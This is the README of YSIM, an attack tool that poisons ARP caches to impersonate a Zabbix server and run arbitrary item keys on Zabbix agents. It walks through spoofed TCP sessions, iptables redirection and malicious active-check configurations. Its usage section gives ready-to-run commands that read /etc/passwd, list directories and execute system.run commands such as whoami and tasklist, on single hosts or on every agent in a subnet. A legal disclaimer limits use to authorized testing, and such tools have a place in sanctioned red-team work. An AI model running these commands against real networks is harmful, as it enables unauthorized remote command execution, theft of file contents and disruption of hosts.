# YSIM

**YSIM** is a Layer-2 (ARP spoofing) attack and assessment tool targeting **Zabbix Agent** deployments.
It lets you intercept and manipulate communication between Zabbix Agents (passive and active) and the
Zabbix Server, discover agents on a local network, and execute arbitrary Zabbix item keys on them —
including `system.run`, file reads (`vfs.file.contents`), directory listings (`vfs.dir.get`) and more.

> ⚠️ **Legal disclaimer**
> This tool is provided for **authorized security testing, red team engagements and lab research only**.
> Using it against systems you do not own or have explicit written permission to test is **illegal**.
> ARP spoofing disrupts the network for the affected hosts. You are solely responsible for your actions.

---

## Features

- **Passive agent discovery** — ARP-sweep a subnet and probe every host on TCP/10050 for a valid
  Zabbix Agent response (`ZBXD` header).
- **Active agent discovery** — impersonate the Zabbix Server (TCP/10051), broadcast spoofed ARP,
  and collect hostnames of active agents as they connect.
- **Targeted passive checks** — query a single passive agent with any item key.
- **Mass active checks** — serve a malicious active-check configuration to every active agent on
  the network and collect their responses.
- **Short command translation** — built-in helpers so you don't have to remember item key syntax:
  - `ls <path> [depth]` → `vfs.dir.get[...]`
  - `cat <file> [-e encoding]` → `vfs.file.contents[...]`
  - `run [-e encoding] <command>` → `system.run[...]` (Windows: auto `chcp 65001` wrapper)
  - `raw <key>` → pass a full item key as-is
- **Result export** — JSON, CSV or TXT output with nicely formatted tables.
- **Clean ARP restoration** — spoofed ARP entries are restored both per-host and via broadcast
  after the scan finishes.
- **No external daemons** — self-contained Python server, `iptables` REDIRECT rules and Scapy probes.

---

## How It Works

YSIM operates at Layer 2 by poisoning ARP caches so that traffic between Zabbix Agents and the Zabbix Server passes through the attacker's machine.

### Passive Agents (TCP/10050)

1. **ARP Sweep** — The tool sends ARP requests across the target CIDR to map active `IP → MAC` pairs.
2. **ARP Spoofing** — For each candidate host, YSIM sends a spoofed ARP Reply claiming that the Zabbix Server's IP (`-s`) is located at the attacker's MAC address.
3. **Raw TCP Handshake** — YSIM opens a raw TCP session to the agent on port `10050` (default) while spoofing the Zabbix Server's source IP.
4. **Zabbix Request** — It sends a `ZBXD` protocol packet containing the requested item key (e.g. `system.uname`, `vfs.file.contents[...]`).
5. **Response Capture & Reassembly** — Incoming TCP segments from the agent are captured with Scapy, reassembled in sequence order, and stripped of the `ZBXD` header.
6. **ARP Restoration** — After probing, YSIM restores the ARP table for all tested hosts (per-host unicast and broadcast).

### Active Agents (TCP/10051)

1. **Server Impersonation** — YSIM starts a local TCP server (default port `10051`) that speaks the Zabbix Server protocol.
2. **Traffic Interception** —
   - With `--redirect-all`, it adds the spoofed server IP as an alias on the interface and installs an `iptables` `REDIRECT` rule to catch connections destined for the real server.
   - With `--agent-ip`, it sends a unicast ARP Reply to a single agent and installs a targeted `iptables` rule.
3. **ARP Poisoning** — Broadcast or unicast spoofed ARP Replies direct agent traffic to the attacker.
4. **Malicious Active Check** — When an agent sends an `active checks` request, YSIM responds with a configuration assigning the chosen item key and a polling delay (`delay`).
5. **Data Collection** — The agent executes the item and sends the result back in an `agent data` request. YSIM extracts the value, prints it, and saves it to the output file if `-o` is specified.
6. **Cleanup** — `iptables` rules, the temporary IP alias, and ARP caches are restored when the scan stops.

---

## Usage

> **Note:** YSIM uses raw sockets, ARP spoofing, and `iptables` rules, so it must be run as **root** (`sudo`).  
> Run `sudo python3 ysim.py -h` to view all available options.

### 1. Passive Agents (TCP/10050)

#### Discover passive agents in a subnet

ARP-sweep the target CIDR and probe every active host on TCP/10050 for a valid Zabbix `ZBXD` response:

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-passive 192.168.1.0/24
```

#### Execute an item key on all discovered passive agents

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-passive 192.168.1.0/24 \
    -c "system.uname"
```

#### Query a single passive agent

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    -t 192.168.1.55 \
    -c "vfs.file.contents[/etc/passwd]"
```

#### Use short commands with a single target

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "run whoami"
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "ls C:\\Users"
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "cat /etc/passwd"
```

#### Tune timing for slow or large networks

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-passive 192.168.1.0/24 \
    --arp-delay 0.5 \
    --arp-scan-timeout 3.0 \
    --timeout 8.0 \
    -c "system.uname"
```

---

### 2. Active Agents (TCP/10051)

#### Discover active agents

Impersonate the Zabbix Server, redirect agent traffic to the local listener, and collect hostnames for 30 seconds:

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-active \
    --redirect-all \
    --scan-duration 30
```

#### Mass data collection from all active agents

Serve a malicious active-check configuration to every active agent on the segment and collect the responses:

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --active-mode \
    --redirect-all \
    -c "vfs.dir.get[C:\\\\Users,,,,,0,,,,,]" \
    --scan-duration 30 \
    -o results.json
```

#### Targeted check against a single active agent

Use `--agent-ip` and `--host` to intercept a specific active agent via a unicast ARP Reply and a targeted `iptables` rule:

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --active-mode \
    --agent-ip 192.168.1.77 \
    --host "WIN-SERVER01" \
    -c "system.run[whoami]"
```

#### Run until interrupted (`Ctrl+C`)

Set `--scan-duration 0` to keep the server running until you stop it manually:

```bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --active-mode --redirect-all \
    -c "system.uname" \
    --scan-duration 0
```

---

### 3. Using Short Commands (`-c`)

YSIM automatically translates short commands into full Zabbix item keys. Full item keys containing `[` are passed through unchanged.

| Short Command | Translated Item Key |
|---|---|
| `ls C:\Users` | `vfs.dir.get[C:\Users,,,,,0,,,,,]` |
| `ls /var/log 1` | `vfs.dir.get[/var/log,,,,,1,,,,,]` |
| `cat /etc/passwd` | `vfs.file.contents[/etc/passwd]` |
| `cat C:\log.txt -e cp1251` | `vfs.file.contents[C:\log.txt,cp1251]` |
| `run whoami` | `system.run["whoami"]` |
| `run -e cp1251 tasklist /v` | `system.run["cmd /c chcp 65001 > nul & tasklist /v"]` |
| `raw vfs.file.size[/etc/passwd]` | `vfs.file.size[/etc/passwd]` |

**Examples:**

```bash
# List a Windows directory (spaces in path do not require quotes)
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "ls C:\Program Files 1"

# Read a file using a specific encoding
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "cat C:\log.txt -e cp1251"

# Execute a Windows command and force UTF-8 console output
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "run -e cp1251 tasklist /v"

# Pass a raw Zabbix item key as-is
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "raw vfs.file.size[/etc/passwd]"
```

---
